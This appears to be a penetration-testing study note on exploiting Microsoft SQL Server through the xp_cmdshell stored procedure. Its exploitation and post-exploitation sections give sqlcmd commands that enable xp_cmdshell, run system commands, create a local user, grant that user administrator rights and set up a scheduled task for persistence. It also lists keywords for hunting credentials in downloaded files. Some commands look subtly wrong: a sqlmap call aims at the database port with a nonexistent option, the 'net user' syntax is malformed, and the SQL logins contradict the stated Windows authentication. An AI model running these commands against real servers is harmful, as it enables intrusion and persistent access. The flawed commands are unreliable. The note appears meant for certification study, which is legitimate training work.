```markdown
---
tags:
  - cpts
  - penetration-testing
  - mssql
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# MSSQL - Port 1433, Windows Authentication, xp_cmdshell

> **🎯 Objective:** Understand how to exploit MSSQL with Windows authentication and the `xp_cmdshell` stored procedure.

---

## 📋 Overview

MSSQL running on port 1433 with Windows authentication enabled can be a target for privilege escalation and lateral movement. The presence of `xp_cmdshell` allows executing system commands directly from SQL queries, which can lead to full control over the server.

**Key Concepts:**
- MSSQL
- Windows Authentication
- xp_cmdshell

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p 1433 --script ms-sql-info <TARGET_IP>
```

### Service-Specific Enumeration
```bash
sqlmap -u "http://<TARGET_IP>:1433/" --dbms=SQLServer --is-dump
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `credentials.xml` | Plaintext credentials |
| `web.config` / `config.php` | DB connection strings |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Enabled xp_cmdshell | High | Critical |
| Weak Windows Authentication | Medium | High |

### Misconfiguration Checklist
- [ ] `xp_cmdshell` is enabled.
- [ ] Weak or default credentials are used.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Enable xp_cmdshell
```bash
sqlcmd -S <TARGET_IP> -U <USERNAME> -P <PASSWORD> -Q "EXEC sp_configure 'show advanced options', 1; RECONFIGURE;"
sqlcmd -S <TARGET_IP> -U <USERNAME> -P <PASSWORD> -Q "EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;"
```

### Attack Vector 2: Execute Commands via xp_cmdshell
```bash
sqlcmd -S <TARGET_IP> -U <USERNAME> -P <PASSWORD> -Q "EXEC master..xp_cmdshell 'whoami'"
sqlcmd -S <TARGET_IP> -U <USERNAME> -P <PASSWORD> -Q "EXEC master..xp_cmdshell 'net user /add testuser Passw0rd!23'"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sqlcmd -S <TARGET_IP> -U <USERNAME> -P <PASSWORD> -Q "EXEC master..xp_cmdshell 'net localgroup administrators testuser /add'"
```

### Persistence & Lateral Movement
```bash
sqlcmd -S <TARGET_IP> -U <USERNAME> -P <PASSWORD> -Q "EXEC master..xp_cmdshell 'schtasks /create /tn MSSQLTask /tr cmd.exe /sc ONLOGON'"
```

---

## 🗺️ Exam Mental Model

```text
MSSQL -> Windows Auth -> xp_cmdshell -> Command Execution -> Privilege Escalation
```

> [!SUCCESS] MSSQL Rule of Thumb
> If `xp_cmdshell` is enabled, consider it a critical vulnerability.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Enable xp_cmdshell | Monitor SQL Server logs for configuration changes. | Disable `xp_cmdshell`. |
| Execute commands via xp_cmdshell | Use Intrusion Detection Systems (IDS) to detect unusual activity. | Harden authentication and restrict permissions. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Enabling `xp_cmdshell` can lead to full system control.
> 2. Weak Windows Authentication is a common misconfiguration.
> 3. Use SQL Server logs for detection of suspicious activities.

---

## 🔗 Related Topics

- [[MSSQL Privilege Escalation]]
- [[Windows Authentication Hardening]]
- [[Command Execution via Stored Procedures]]

---

## 🧪 Practice

- [ ] HTB Room: MSSQL
- [ ] CTF Challenge: SQL Injection
- [ ] Reproduce exploit manually without tools
```